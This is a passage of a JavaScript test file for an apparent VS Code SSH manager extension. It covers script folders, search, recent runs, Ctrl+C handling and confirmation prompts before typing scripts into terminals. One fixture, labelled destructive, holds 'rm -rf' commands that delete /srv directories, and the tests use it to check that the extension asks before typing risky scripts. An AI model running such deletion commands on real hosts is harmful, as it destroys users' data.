  assert.deepStrictEqual(renamed.file.folders, { Net: { color: 'blue', updated: 50 }, 'Net/Mail': { updated: 50 }, Tools: { updated: 7 } }, 'the color and the empty folder go along');
  assert.deepStrictEqual(renamed.file.deletedFolders, { network: 50, 'network/mail': 50 }, 'the old paths do not come back from another computer');
  assert.deepStrictEqual(renamed.file.deleted, { s_gone: 3 });
  assert.deepStrictEqual(m.mergeScriptsFiles(renamed.file, file, 60).folders, renamed.file.folders);
  assert.deepStrictEqual(m.folderPaths(m.mergeScriptsFiles(renamed.file, file, 60)), ['Net', 'Net/DNS', 'Net/DNS/Zones', 'Net/Mail', 'Tools', 'Web']);
  // only the capitals: nothing is deleted
  const capitals = m.moveFolder(file, 'Network', 'NETWORK', 50).file;
  assert.deepStrictEqual([capitals.folders, capitals.deletedFolders], [{ NETWORK: { color: 'blue', updated: 50 }, 'NETWORK/Mail': { updated: 50 }, Tools: { updated: 7 } }, undefined]);
  assert.strictEqual(m.moveFolder(file, 'Network', 'Network', 50).file, file);
  // into another folder
  const nested = m.moveFolder(file, 'Web', 'Tools/Web', 50).file;
  assert.deepStrictEqual([where(nested).s_4, m.folderTree(nested).all.find(f => f.path === 'Tools').count], ['Tools/Web', 1]);
  // out of the folder it is in: that folder stays, empty
  const out = m.moveFolder(nested, 'Tools/Web', 'Web', 60).file;
  assert.deepStrictEqual([where(out).s_4, out.folders.Tools], ['Web', { updated: 7 }]);
  const lone = m.moveFolder({ version: 1, scripts: [s('s_1', 'A/B')] }, 'A/B', 'B', 60).file;
  assert.deepStrictEqual([m.folderPaths(lone), lone.folders], [['A', 'B'], { A: { updated: 60 } }], 'a folder that held only the folder that left is noted, so it stays');
  // what is refused, and changes nothing
  const refused = (from, to, f = file) => { const r = m.moveFolder(f, from, to, 50); assert.strictEqual(r.file, f); return r.error; };
  assert.strictEqual(refused('Network', 'Network/DNS/Network'), 'A folder cannot be moved into itself or into one of its own folders.');
  assert.strictEqual(refused('Network', 'network/Network'), 'A folder cannot be moved into itself or into one of its own folders.');
  assert.strictEqual(refused('Web', 'tools'), 'There is already a folder “Tools” there.');
  assert.strictEqual(refused('Web', 'Network/dns'), 'There is already a folder “DNS” there.');
  assert.strictEqual(refused('Nowhere', 'Else'), 'That folder is no longer there.');
  assert.strictEqual(refused('Web', '/'), 'That folder is no longer there.');
  // Network is three levels: under one folder it still fits, under two it would be five
  assert.strictEqual(m.moveFolderProblem(file, 'Network', 'Tools/Network'), undefined);
  const deep = m.addFolder(file, 'Tools/Inner', 9);
  assert.strictEqual(refused('Network', 'Tools/Inner/Network', deep), 'Folders can be at most 4 levels deep.');
  assert.strictEqual(refused('Web', 'a/b/c/d/Web'), 'Folders can be at most 4 levels deep.');
  assert.strictEqual(m.moveFolderProblem(deep, 'Web', 'Tools/Inner/x/Web'), undefined);

  // deleting: the scripts move to the folder it was in, and none is lost
  const gone = m.removeFolder(file, 'Network/DNS', 90);
  assert.deepStrictEqual(where(gone), { s_1: 'Network', s_2: 'Network', s_3: 'Network', s_4: 'Web', s_5: undefined });
  const top = m.removeFolder(file, 'network', 90);
  assert.deepStrictEqual(where(top), { s_1: undefined, s_2: undefined, s_3: undefined, s_4: 'Web', s_5: undefined });
  assert.strictEqual(top.scripts.length, file.scripts.length);
  assert.deepStrictEqual([top.folders, top.deletedFolders, top.deleted], [{ Tools: { updated: 7 } }, { network: 90, 'network/mail': 90 }, { s_gone: 3 }]);
  assert.strictEqual(m.removeFolder(file, 'Nowhere', 90), file);
  const kept = m.removeFolder({ version: 1, scripts: [], folders: { 'A/B': { updated: 1 } } }, 'A/B', 90);
  assert.deepStrictEqual(m.folderPaths(kept), ['A'], 'the folder it was in stays');

  // moving scripts: into a folder, out of every folder, and the folder they leave stays
  const moved = m.moveScripts(file, ['s_4', 's_5', 's_none'], 'network/dns', 70);
  assert.deepStrictEqual(where(moved), { s_1: 'Network', s_2: 'Network/DNS', s_3: 'network/dns/Zones', s_4: 'Network/DNS', s_5: 'Network/DNS' });
  assert.deepStrictEqual([moved.scripts[3].updated, moved.folders.Web], [70, { updated: 70 }]);
  assert.strictEqual(m.moveScripts(file, ['s_2'], 'Network/DNS', 70), file);
  assert.strictEqual(m.moveScripts(file, [], 'Web', 70), file);
  assert.strictEqual(m.moveScripts(file, ['s_1'], '', 70).scripts[0].folder, undefined);
});

test('search needs every word, anywhere in the script', () => {
  const scripts = [
    { id: 's_1', name: 'Restart nginx', description: 'After a config change', folder: 'Web', tags: ['prod'], body: 'systemctl restart nginx', updated: 1 },
    { id: 's_2', name: 'Disk space', body: 'df -h', variants: { macos: 'df -H # nginx is not here' }, updated: 1 },
    { id: 's_3', name: 'Tail the log', folder: 'Web', body: 'tail -f /var/log/nginx/error.log', updated: 1 },
  ];
  const names = q => m.searchScripts(scripts, q).map(s => s.name);
  assert.deepStrictEqual(names(''), ['Restart nginx', 'Disk space', 'Tail the log']);
  assert.deepStrictEqual(names('NGINX'), ['Restart nginx', 'Disk space', 'Tail the log'], 'a match in the name comes first');
  assert.deepStrictEqual(names('web nginx'), ['Restart nginx', 'Tail the log']);
  assert.deepStrictEqual(names('prod restart'), ['Restart nginx']);
  assert.deepStrictEqual(names('  config   change '), ['Restart nginx']);
  assert.deepStrictEqual(names('macos'), ['Disk space']);
  assert.deepStrictEqual(names('nginx postgres'), []);
});

test('the first line of a script, for the list', () => {
  assert.strictEqual(m.firstLine(script({ body: 'df -h' })), 'df -h');
  assert.strictEqual(m.firstLine(script({ body: '#!/bin/bash\n# what it does\n\n  set -e\napt update' })), 'set -e …');
  assert.strictEqual(m.firstLine(script({ body: '# only a comment' })), '# only a comment');
  assert.strictEqual(m.firstLine(script({ variants: { apk: 'apk   update' } })), 'apk update');
  assert.strictEqual(m.firstLine(script()), '');
  assert.strictEqual(m.firstLine(script({ body: 'x'.repeat(100) })), 'x'.repeat(79) + '…');
  assert.strictEqual(m.firstLine(script({ body: 'echo 123456789' }), 8), 'echo 12…');
});

test('recently run scripts: this host first, then anywhere, none twice, only ones that still exist', () => {
  let recent = [];
  recent = m.noteRun(recent, 's_1', 'store-web-1', 10);
  recent = m.noteRun(recent, 's_2', 'store-db', 20);
  recent = m.noteRun(recent, 's_3', 'store-web-1', 30);
  recent = m.noteRun(recent, 's_gone', 'store-web-1', 40);
  recent = m.noteRun(recent, 's_1', 'store-db', 50);
  recent = m.noteRun(recent, 's_1', 'store-web-1', 60);
  assert.deepStrictEqual(recent, [
    { id: 's_1', host: 'store-web-1', at: 60 }, { id: 's_1', host: 'store-db', at: 50 }, { id: 's_gone', host: 'store-web-1', at: 40 },
    { id: 's_3', host: 'store-web-1', at: 30 }, { id: 's_2', host: 'store-db', at: 20 },
  ]);
  const scripts = ['s_1', 's_2', 's_3', 's_4'].map(id => ({ id, name: id, body: 'x', updated: 1 }));
  const ids = (...args) => m.recentScripts(recent, scripts, ...args).map(s => s.id);
  assert.deepStrictEqual(ids('store-web-1', 3), ['s_1', 's_3', 's_2']);
  assert.deepStrictEqual(ids('store-db', 3), ['s_1', 's_2', 's_3']);
  assert.deepStrictEqual(ids('store-staging', 2), ['s_1', 's_3'], 'a host with no runs gets the last ones run anywhere');
  assert.deepStrictEqual(ids(undefined, 5), ['s_1', 's_3', 's_2']);
  assert.deepStrictEqual(ids('store-web-1', 3, new Set(['s_1'])), ['s_3', 's_2'], 'favorites are not repeated');
  assert.deepStrictEqual(ids('store-web-1', 0), []);
  // at most 50 are kept, and whatever was stored before is read with care
  let many = [];
  for (let i = 0; i < 60; i++) {
    many = m.noteRun(many, `s_${i}`, 'store-web-1', i);
  }
  assert.strictEqual(many.length, 50);
  assert.strictEqual(many[0].id, 's_59');
  assert.deepStrictEqual(m.noteRun('junk', 's_1', 'h', 1), [{ id: 's_1', host: 'h', at: 1 }]);
  assert.deepStrictEqual(m.noteRun([null, { id: 5 }, { id: 's_2', host: 'h', at: 0 }], 's_1', 'h', 1, 2), [{ id: 's_1', host: 'h', at: 1 }, { id: 's_2', host: 'h', at: 0 }]);
  assert.deepStrictEqual(m.recentScripts(undefined, scripts, 'h', 3), []);
});

// ---------------------------------------------------------------- Ctrl+C (needs a running process, so these wait)

/** Runs a line in a process group of its own and sends that group Ctrl+C once the script has said "start". */
const interrupt = (line, env = {}, signal = 'SIGINT') => new Promise(resolve => {
  const child = cp.spawn('sh', ['-c', line], { detached: true, stdio: ['ignore', 'pipe', 'pipe'], env: { ...process.env, ...env } });
  const group = signal => { try { process.kill(-child.pid, signal); } catch { /* already gone */ } };
  let out = '';
  let sent = false;
  const giveUp = setTimeout(() => group('SIGKILL'), 20000);
  child.stdout.on('data', d => {
    out += d;
    if (!sent && out.includes('start')) {
      sent = true;
      setTimeout(() => group(signal), 300); // the sleep has started by then
    }
  });
  child.on('close', status => { clearTimeout(giveUp); resolve({ status, out }); });
});

const waiting = [];
if (POSIX) {
  const LONG = 'echo start\nsleep 30\necho not-reached';
  // After Ctrl+C the terminal has written "^C" and left the cursor behind it. That line is ended first, so a blank line
  // still stands between what the script printed and its result.
  const STOPPED = '\n' + FINISHED(130);
  waiting.push(['Ctrl+C ends the script, and the result is still shown or the login shell still starts', async () => {
    const dir = tmp();
    try {
      // the line of a new connection: it ends with 0, and what is shown says 130
      let r = await interrupt(connectLine(LONG, { mode: 'close' }));
      assert.deepStrictEqual([r.out, r.status], ['start\n' + STOPPED, 0]);
      r = await interrupt(connectLine(LONG, { mode: 'stay' }), { SHELL: fakeShell(dir) });
      assert.deepStrictEqual([r.out, r.status], [`start\n\nLOGIN in ${fs.realpathSync(process.cwd())} with -l\n`, 0]);
      r = await interrupt(connectLine(LONG, { mode: 'close', root: true }), fakeSudo(dir).env);
      assert.deepStrictEqual([r.out, r.status], ['start\n' + STOPPED, 0], 'also behind sudo');
      if (has('bash')) {
        r = await interrupt(connectLine('#!/bin/bash\n' + LONG, { mode: 'close' }));
        assert.deepStrictEqual([r.out, r.status], ['start\n' + STOPPED, 0], 'also with another shell');
      }
      if (has('python3')) {
        const scratch = fs.mkdtempSync(path.join(dir, 'tmp-'));
        r = await interrupt(connectLine('#!/usr/bin/env python3\nimport time\nprint("start", flush=True)\ntime.sleep(30)', { mode: 'close' }), { TMPDIR: scratch });
        assert.deepStrictEqual([r.out, r.status], ['start\n' + STOPPED, 0]);
        assert.deepStrictEqual(fs.readdirSync(scratch), [], 'the temporary file is removed after Ctrl+C too');
      }
      // a command that deals with Ctrl+C itself does not make the script go on: the user asked to stop
      r = await interrupt(connectLine("sh -c 'trap \"echo caught; exit 0\" INT; echo start; while :; do sleep 1; done'\necho went-on", { mode: 'close' }));
      assert.deepStrictEqual([r.out, r.status], ['start\ncaught\n' + STOPPED, 0]);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  }]);

  const fileRunner = has('perl')
    ? '#!/usr/bin/env perl\n$| = 1;\nprint "start\\n";\nsleep 30;\n'
    : has('python3') ? '#!/usr/bin/env python3\nimport time\nprint("start", flush=True)\ntime.sleep(30)\n' : undefined;
  if (fileRunner) {
    waiting.push(['a closed terminal or a lost connection does not leave the temporary file of a #! script behind', async () => {
      const dir = tmp();
      try {
        const sudo = fakeSudo(dir);
        const shell = fakeShell(dir);
        for (const signal of ['SIGHUP', 'SIGTERM']) {
          for (const o of [{ mode: 'close' }, { mode: 'stay' }, { mode: 'close', root: true }]) {
            const scratch = fs.mkdtempSync(path.join(dir, 'tmp-'));
            const r = await interrupt(connectLine(fileRunner, o), { ...sudo.env, TMPDIR: scratch, SHELL: shell }, signal);
            assert.strictEqual(r.out.split('\n')[0], 'start', 'it was running');
            assert.deepStrictEqual(fs.readdirSync(scratch), [], `after ${signal}, ${JSON.stringify(o)}`);
          }
        }
      } finally {
        fs.rmSync(dir, { recursive: true, force: true });
      }
    }]);
  }
}

// ================================================================ typing a script into a terminal, with a stand-in for the editor

/**
 * `out/scriptsController` over a made-up config, with just enough of the `vscode` module: every message, dialog, list and
 * input box is noted in `said` and answered from `answers` (nothing waiting = closed without an answer). `ssh` is a
 * stand-in first on PATH, and the home folder is a made-up one: the real `~/.ssh` is never looked at.
 */
function typingWorld(dir, o = {}) {
  const said = [];
  const answers = [];
  const settings = {};
  const written = [];
  const commands = [];
  /** set to a text to have the next write of a setting fail with it, as for a settings file that cannot be written */
  const refuse = { write: '' };
  const take = (kind, what) => {
    said.push({ kind, ...what });
    const at = answers.findIndex(a => a[0] === kind);
    if (at < 0) {
      return undefined;
    }
    const [[, answer]] = answers.splice(at, 1);
    return typeof answer === 'function' ? answer(what) : answer;
  };
  class Emitter {
    constructor() {
      this.listeners = [];
      this.event = fn => { this.listeners.push(fn); return { dispose() {} }; };
    }
    fire(value) { this.listeners.forEach(fn => fn(value)); }
    dispose() {}
  }
  const message = (text, ...rest) => {
    const o = rest.length && rest[0] !== null && typeof rest[0] === 'object' ? rest.shift() : {};
    return Promise.resolve(take(o.modal ? 'dialog' : 'message', { text, detail: o.detail, buttons: rest }));
  };
  // `pid`: the process of the terminal's shell, when the test has a real one for it. Without, nothing can be said about what runs in it.
  const terminal = (name, options, pid) => ({
    name, creationOptions: options ?? {}, processId: Promise.resolve(pid), exitStatus: undefined, sent: [],
    show() {},
    sendText(text, enter = true) { this.sent.push([text, enter]); },
  });
  const nothing = () => ({ dispose() {} });
  const window = {
    terminals: [],
    activeTerminal: undefined,
    onDidCloseTerminal: nothing, onDidChangeActiveTerminal: nothing, onDidOpenTerminal: nothing, onDidChangeWindowState: nothing,
    showInformationMessage: message, showWarningMessage: message, showErrorMessage: message,
    showQuickPick: (items, o = {}) => Promise.resolve(take('list', { items, title: o.title })),
    showInputBox: (o = {}) => Promise.resolve(take('box', { prompt: o.prompt, password: o.password === true })),
    setStatusBarMessage: text => { said.push({ kind: 'status', text }); return nothing(); },
    withProgress: (o, task) => task({ report() {} }, { isCancellationRequested: false, onCancellationRequested: nothing }),
    createTerminal: o => { const t = terminal(o.name, o); window.terminals.push(t); return t; },
    showTextDocument: doc => Promise.resolve({ document: doc }),
    tabGroups: { all: [], close: () => Promise.resolve(true) },
  };
  const Uri = {
    file: p => ({ scheme: 'file', fsPath: p, path: p }),
    from: o => ({ scheme: o.scheme, path: o.path, fsPath: o.path }),
    joinPath: (base, ...parts) => Uri.file(path.join(base.fsPath, ...parts)),
  };
  const vscode = {
    EventEmitter: Emitter,
    Disposable: class { dispose() {} },
    ThemeIcon: class { constructor(id) { this.id = id; } },
    TabInputText: class {},
    Uri,
    QuickPickItemKind: { Separator: -1 },
    QuickInputButtons: { Back: {} },
    ProgressLocation: { Window: 10 },
    ConfigurationTarget: { Global: 1, Workspace: 2 },
    window,
    workspace: {
      getConfiguration: section => ({
        get: (key, fallback) => (settings[`${section}.${key}`] === undefined ? fallback : settings[`${section}.${key}`]),
        inspect: key => ({ globalValue: settings[`${section}.${key}`] }),
        update: (key, value, target) => {
          if (refuse.write) {
            const why = refuse.write;
            refuse.write = '';
            return Promise.reject(new Error(why));
          }
          written.push([`${section}.${key}`, value, target]);
          settings[`${section}.${key}`] = value;
          return Promise.resolve();
        },
      }),
      onDidChangeConfiguration: nothing,
      registerTextDocumentContentProvider: nothing,
      openTextDocument: uri => Promise.resolve({ uri, getText: () => '' }),
    },
    commands: {
      executeCommand: (id, ...args) => {
        commands.push([id, ...args]);
        if (id === 'workbench.action.terminal.newLocal') {
          // "Create New Integrated Terminal (Local)": VS Code starts it in a folder of this computer, given as an address
          const t = terminal('zsh', local.plain ? {} : { cwd: Uri.file(home) }, local.pid);
          window.terminals.push(t);
          window.activeTerminal = t;
        }
        return Promise.resolve();
      },
    },
    env: { remoteName: undefined, appName: 'Code', clipboard: { writeText: () => Promise.resolve() } },
  };
  /** the next local terminal of a remote window: `pid` is its shell, `plain` leaves out what VS Code tells about such a terminal */
  const local = { pid: undefined, plain: false };

  const home = path.join(dir, 'home');
  const bin = path.join(dir, 'bin');
  fs.mkdirSync(path.join(home, '.ssh'), { recursive: true });
  fs.mkdirSync(bin);
  // a stand-in for ssh: it says where a host points, and connects to nothing
  fs.writeFileSync(path.join(bin, 'ssh'),
    `#!${process.execPath}\nif (process.argv.includes('-G')) { process.stdout.write('hostname 203.0.113.10\\nuser deploy\\nport 22\\n'); process.exit(0); }\nprocess.exit(255);\n`, { mode: 0o755 });
  const config = path.join(dir, 'config');
  fs.writeFileSync(config, o.config ?? '#@host os=ubuntu:24.04:apt:x64:systemd:bash\nHost store-web-1\n    HostName 203.0.113.10\n');
  settings['sshManager.local.configFile'] = config;
  settings['sshManager.market.updates'] = false;
  // a catalog the user added, which nobody checked
  const team = path.join(dir, 'team.json');
  fs.writeFileSync(team, JSON.stringify({ schema: 1, version: 1, name: 'Team tools', categories: [{ id: 'essentials', title: 'Essentials' }], packs: [{ id: 'team', title: 'Team' }], apps: [],
    commands: [{ id: 'say', pack: 'team', title: 'Say hello', description: 'Prints a greeting.', os: ['linux'], cmd: 'echo hello\necho again', needsRoot: false, danger: 'safe', interactive: false }] }));
  settings['sshManager.market.catalogs'] = [team];

  const before = { HOME: process.env.HOME, USERPROFILE: process.env.USERPROFILE, PATH: process.env.PATH };
  process.env.HOME = home;
  process.env.USERPROFILE = home;
  process.env.PATH = bin + path.delimiter + process.env.PATH;
  const Module = require('module');
  const realLoad = Module._load;
  Module._load = function (request, ...rest) {
    return request === 'vscode' ? vscode : realLoad.call(this, request, ...rest);
  };
  // a world before this one left the compiled files holding its stand-in: they are loaded again, with this one
  const out = path.join(__dirname, '..', 'out') + path.sep;
  for (const file of Object.keys(require.cache)) {
    if (file.startsWith(out)) {
      delete require.cache[file];
    }
  }
  // the window is made a remote one, when the test wants that, before anything of the extension looks at it
  o.setup?.(vscode);
  const { Store } = require('../out/store');
  const { CatalogService } = require('../out/catalogService');
  const { ScriptsController } = require('../out/scriptsController');
  const memento = () => {
    const data = {};
    return { get: (key, fallback) => (key in data ? data[key] : fallback), update: (key, value) => { data[key] = value; return Promise.resolve(); }, keys: () => Object.keys(data) };
  };
  const globalState = memento();
  // the note that explains a packed line comes once per session: it is switched off here ("Don't Show Again"), so the
  // tests that count messages count their own, and it has a test to itself that switches it back on
  void globalState.update('scripts.packedNote.off', true);
  // what a window has of its own: its state, and the rest that the extension is handed when it starts in it
  const makeContext = () =>
    ({ extensionUri: Uri.file(path.join(__dirname, '..')), globalStorageUri: Uri.file(path.join(dir, 'storage')), globalState, workspaceState: memento(), subscriptions: [] });
  const context = makeContext();
  const log = [];
  const store = new Store(path.join(dir, 'old-backups'), line => log.push(line));
  // the catalog is read from the files of the repository and of the user: asking the network would be a mistake of the test
  const catalog = new CatalogService(context, line => log.push(line), () => { throw new Error('the network was asked'); });
  const picked = [];
  const others = [];
  /** the window each controller started in */
  const contexts = new Map();
  const make = ctx => {
    const c = new ScriptsController(ctx, store, catalog, {
      log: line => log.push(line),
      pickHost: async () => { picked.push(1); return undefined; },
      noteConnected: () => undefined,
    });
    contexts.set(c, ctx);
    return c;
  };
  const controller = make(context);
  /** real shells with nothing running in them, each standing for a terminal after `exit` on the server */
  const shells = [];
  /** the one terminal that is open from now on: the ones before it are closed */
  const only = t => {
    for (const old of window.terminals) {
      old.exitStatus = { code: 0 };
    }
    window.terminals = t ? [t] : [];
    window.activeTerminal = t;
    return t;
  };
  return {
    said, answers, settings, written, commands, refuse, window, controller, catalog, picked, vscode, terminal, local, log, bin, shells, only, store, globalState,
    /** the extension as it starts in another window (the stand-in is to be that window by then): the same scripts and config, a state of its own */
    another() { const c = make(makeContext()); others.push(c); return c; },
    /** the extension as it starts again in the window of `c`, after Reload Window */
    reloaded(c) { const again = make(contexts.get(c)); others.push(again); return again; },
    /** what the extension keeps with the window of `c` */
    stateOf: c => contexts.get(c).workspaceState,
    /** a terminal the user opened: what it is connected to is not known */
    plain: () => only(terminal('zsh')),
    /** a terminal that Connect in Terminal opened to a host */
    session(alias) { const t = only(terminal(alias)); controller.noteTerminal(t, alias); return t; },
    /**
     * a terminal that Connect in Terminal opened to a host, in which ssh has ended: what is typed there lands in a shell on this
     * computer. The list of processes of this computer is really asked about it.
     */
    ended(alias) {
      const shell = cp.spawn('sh', ['-c', 'read scm_x'], { stdio: ['pipe', 'ignore', 'ignore'] });
      shells.push(shell);
      const t = only(terminal(alias, undefined, shell.pid));
      controller.noteTerminal(t, alias);
      return t;
    },
    /** no terminal is open */
    none: () => only(undefined),
    /** the terminals a run opened */
    opened: () => window.terminals.filter(t => t.creationOptions.shellPath !== undefined),
    close() {
      shells.forEach(shell => shell.kill());
      Module._load = realLoad;
      Object.assign(process.env, before);
      controller.dispose?.();
      others.forEach(c => c.dispose?.());
      store.dispose?.();
    },
  };
}

if (POSIX) {
  const DONT_ASK = "Don't Ask Again";
  const ANYWAY = 'Type Into the Active Terminal Anyway';
  const KEY = 'sshManager.scripts.askBeforeTyping';
  const packed = line => /^sh -c 'echo [A-Za-z0-9+/=]+ \| /.test(line);
  const unpacked = line => Buffer.from(/^sh -c 'echo ([A-Za-z0-9+/=]+) \| /.exec(line)[1], 'base64').toString('utf8');

  waiting.push(['typing a script: every question before it has Don\'t Ask Again; switched off, a click types at once and nothing that runs loses its question', async () => {
    const dir = tmp();
    const w = typingWorld(dir);
    try {
      const c = w.controller;
      const put = async o => (await c.put(o)).script;
      const type = (s, o = {}) => c.run({ id: s.id }, { how: 'paste', ...o });
      const quiet = () => w.said.filter(x => x.kind === 'dialog' || x.kind === 'list').length === 0;
      const reset = () => { w.said.length = 0; w.answers.length = 0; w.written.length = 0; w.commands.length = 0; };
      const web = c.hostByName('store-web-1');
      assert.ok(web, 'the made-up config is the one that is read');

      const disk = await put({ name: 'Disk space', danger: 'safe', body: 'df -h' });
      const steps = await put({ name: 'Two steps', body: 'cd /srv\nif [ -d app ]; then ls -la app; fi' });
      const wipe = await put({ name: 'Wipe', danger: 'destructive', body: 'rm -rf /srv/cache\nfor d in tmp old; do rm -rf "/srv/$d"; done' });
      const restart = await put({ name: 'Restart nginx', root: true, body: 'systemctl restart nginx' });
      const long = await put({ name: 'Long', body: Array.from({ length: 20 }, (_, i) => `echo ${i}`).join('\n') });
      const asks = await put({ name: 'Tail a log', danger: 'safe', body: 'tail -n 20 /var/log/{{service}}.log' });
      const secret = await put({ name: 'Call the API', danger: 'safe', body: 'curl -H "X-Key: {{api_token}}" localhost' });
      const windows = await put({ name: 'Windows only', body: '', variants: { windows: 'Get-Date' } });
      // packed into one line it is longer than a session takes
      const huge = await put({ name: 'Huge', danger: 'safe', body: Array.from({ length: 900 }, (_, i) => `echo ${i} ${((i + 1) * 2654435761 % 4294967296).toString(36)}`).join('\n') });
      for (const s of [disk, steps, wipe, restart, long, asks, secret, windows, huge]) {
        assert.ok(s && s.id, 'the scripts were saved');
      }

      // ---- the setting is on (it is, until the user says otherwise): as before, with one more button
      assert.strictEqual(c.askBeforeTyping(), true);
      w.settings[KEY] = 'no';
      assert.strictEqual(c.askBeforeTyping(), true, 'only a real false switches the question off');
      delete w.settings[KEY];

      // a terminal that was not opened to a host from here: asked, also for a line that can be read
      let term = w.plain();
      await type(disk);
      let d = w.said.find(x => x.kind === 'dialog');
      assert.strictEqual(d.text, 'The active terminal was not opened to a host from here.');
      assert.deepStrictEqual(d.buttons, ['Run on a Host…', ANYWAY, DONT_ASK]);
      assert.ok(d.detail.endsWith(`Typing never presses Enter. “${DONT_ASK}” types it, and from then on a script is typed without a question first.`));
      assert.deepStrictEqual([term.sent, w.written], [[], []], 'closed without an answer: nothing is typed and nothing is written');
      reset();
      w.answers.push(['dialog', ANYWAY]);
      await type(disk);
      assert.deepStrictEqual([term.sent, w.written], [[['df -h', false]], []], 'the button it had: typed without Enter, and the setting stays');

      // Don't Ask Again there: typed once into that terminal, the setting is written to the user settings, and one message
      // says where it is switched back on. A packed script is not asked about a second time on the way.
      reset();
      term = w.plain();
      w.answers.push(['dialog', DONT_ASK], ['message', 'Open Settings']);
      await type(steps);
      assert.strictEqual(w.said.filter(x => x.kind === 'dialog').length, 1, 'one question, not two');
      assert.strictEqual(term.sent.length, 1);
      assert.ok(packed(term.sent[0][0]) && term.sent[0][1] === false);
      assert.strictEqual(unpacked(term.sent[0][0]), e.buildPayload('cd /srv\nif [ -d app ]; then ls -la app; fi', { family: 'unknown', mode: 'session' }));
      assert.deepStrictEqual(w.written, [[KEY, false, 1]], 'ConfigurationTarget.Global');
      const told = w.said.filter(x => x.kind === 'message');
      assert.deepStrictEqual(told.map(x => [x.text, x.buttons]),
        [['Scripts are now typed into the terminal without a question first. You can switch the question back on in Settings → Scripts & Market.', ['Open Settings']]]);
      await new Promise(r => setImmediate(r));
      assert.deepStrictEqual(w.commands, [['sshManager.settingsPage', 'scripts']], 'its button opens that section of the settings page');
      assert.strictEqual(c.askBeforeTyping(), false);

      // when the setting cannot be written, the click is still answered (typed once, one question), and the question stays on
      delete w.settings[KEY];
      reset();
      term = w.plain();
      w.refuse.write = 'the settings file is read-only';
      w.answers.push(['dialog', DONT_ASK]);
      await type(steps);
      assert.deepStrictEqual([w.said.filter(x => x.kind === 'dialog').length, term.sent.length, term.sent[0][1], w.written], [1, 1, false, []]);
      assert.deepStrictEqual(w.said.filter(x => x.kind === 'message').map(x => x.text), ['SSH Config Manager: could not save the setting: the settings file is read-only']);
      assert.strictEqual(c.askBeforeTyping(), true);

      // Don't Ask Again switches the question off where the script is typed, not before: a click that types nothing leaves the
      // setting as it was, and nothing is said about it. Esc at a question of the script itself:
      const tick = () => new Promise(r => setImmediate(r));
      const shown = () => w.said.filter(x => x.kind !== 'status').map(x => [x.kind, x.text ?? x.prompt]);
      reset();
      term = w.plain();
      w.answers.push(['dialog', DONT_ASK]);
      await type(asks);
      assert.deepStrictEqual(w.said.filter(x => x.kind !== 'status').map(x => x.kind), ['dialog', 'box']);
      assert.deepStrictEqual([term.sent, w.written], [[], []], 'Esc at the question of the script: nothing typed, so nothing switched off');
      // … a script that cannot be typed into this terminal
      reset();
      w.answers.push(['dialog', DONT_ASK]);
      await type(windows);
      assert.deepStrictEqual(shown().slice(1), [['message', '“Windows only” is written for Windows servers only, and it is not known what this terminal is connected to.']]);
      assert.deepStrictEqual([term.sent, w.written], [[], []]);
      // … and one that is too long to type
      reset();
      w.answers.push(['dialog', DONT_ASK]);
      await type(huge);
      await tick();
      assert.deepStrictEqual(shown().slice(1), [['message', '“Huge” is too long to type into an open session.']]);
      assert.deepStrictEqual([term.sent, w.written], [[], []]);
      assert.strictEqual(c.askBeforeTyping(), true, 'the question is still on');
      // with its answer given, the script is typed once and the setting is written once
      reset();
      w.answers.push(['dialog', DONT_ASK], ['box', 'nginx']);
      await type(asks);
      assert.deepStrictEqual([term.sent, w.written], [[['tail -n 20 /var/log/nginx.log', false]], [[KEY, false, 1]]]);
      assert.strictEqual(w.said.filter(x => x.kind === 'message').length, 1);
      delete w.settings[KEY];

      // a terminal that was opened to a host from here, in which ssh has ended: it is a shell on this computer again, so it is asked about too
      reset();
      term = w.ended('store-web-1');
      await type(disk);
      d = w.said.find(x => x.kind === 'dialog');
      assert.strictEqual(d.text, 'The active terminal is not connected to store-web-1 now.');
      assert.match(d.detail, /^ssh is not running in it, so the script is not typed into it by itself\./);
      assert.deepStrictEqual(d.buttons, ['Run on a Host…', ANYWAY, DONT_ASK]);
      assert.deepStrictEqual([term.sent, w.written], [[], []], 'closed without an answer: nothing lands at the prompt of this computer');
      reset();
      w.answers.push(['dialog', DONT_ASK]);
      await type(disk);
      assert.deepStrictEqual([w.said.filter(x => x.kind === 'dialog').length, term.sent, w.written], [1, [['df -h', false]], [[KEY, false, 1]]], 'Don\'t Ask Again: typed once, written once');
      assert.strictEqual(w.said.filter(x => x.kind === 'message').length, 1);
      delete w.settings[KEY];

      // the question about a packed line in a host's terminal: the same button, next to the one it had
      reset();
      term = w.session('store-web-1');
      await type(disk);
      assert.ok(quiet(), 'a line that can be read was never asked about in a host\'s terminal');
      assert.deepStrictEqual(term.sent, [['df -h', false]]);
      reset();
      await type(restart);
      d = w.said.find(x => x.kind === 'dialog');
      assert.strictEqual(d.text, 'Type “Restart nginx” into the terminal of store-web-1?');
      assert.deepStrictEqual(d.buttons, ['Type Into Terminal', DONT_ASK]);
      assert.strictEqual(term.sent.length, 1, 'Esc: nothing typed');
      reset();
      w.answers.push(['dialog', 'Type Into Terminal']);
      await type(restart);
      assert.deepStrictEqual([term.sent.length, packed(term.sent[1][0]), term.sent[1][1], w.written], [2, true, false, []], 'the button it had');
      reset();
      w.answers.push(['dialog', DONT_ASK]);
      await type(wipe);
      assert.deepStrictEqual([term.sent.length, packed(term.sent[2][0]), term.sent[2][1]], [3, true, false], 'typed once');
      assert.deepStrictEqual(w.written, [[KEY, false, 1]]);
      assert.strictEqual(w.said.filter(x => x.kind === 'message').length, 1, 'and said once');

      // its second form, after Show Full Script: a list, with the same choice in it
      delete w.settings[KEY];
      reset();
      w.answers.push(['dialog', 'Show Full Script'], ['list', p => p.items.find(i => i.label.endsWith(DONT_ASK))]);
      await type(long);
      assert.deepStrictEqual(w.said.find(x => x.kind === 'dialog').buttons, ['Type Into Terminal', DONT_ASK, 'Show Full Script']);
      const list = w.said.find(x => x.kind === 'list');
      assert.deepStrictEqual(list.items.map(i => i.label), ['$(play) Type Into Terminal', `$(check-all) ${DONT_ASK}`, '$(close) Cancel']);
      assert.strictEqual(list.title, 'Type “Long” into the terminal of store-web-1?');
      assert.deepStrictEqual([term.sent.length, term.sent[3][1], w.written], [4, false, [[KEY, false, 1]]]);
      reset();
      delete w.settings[KEY];
      w.answers.push(['dialog', 'Show Full Script'], ['list', p => p.items.find(i => i.label.endsWith('Cancel'))]);
      await type(await put({ name: 'Long too', body: long.body + '\necho end' }));
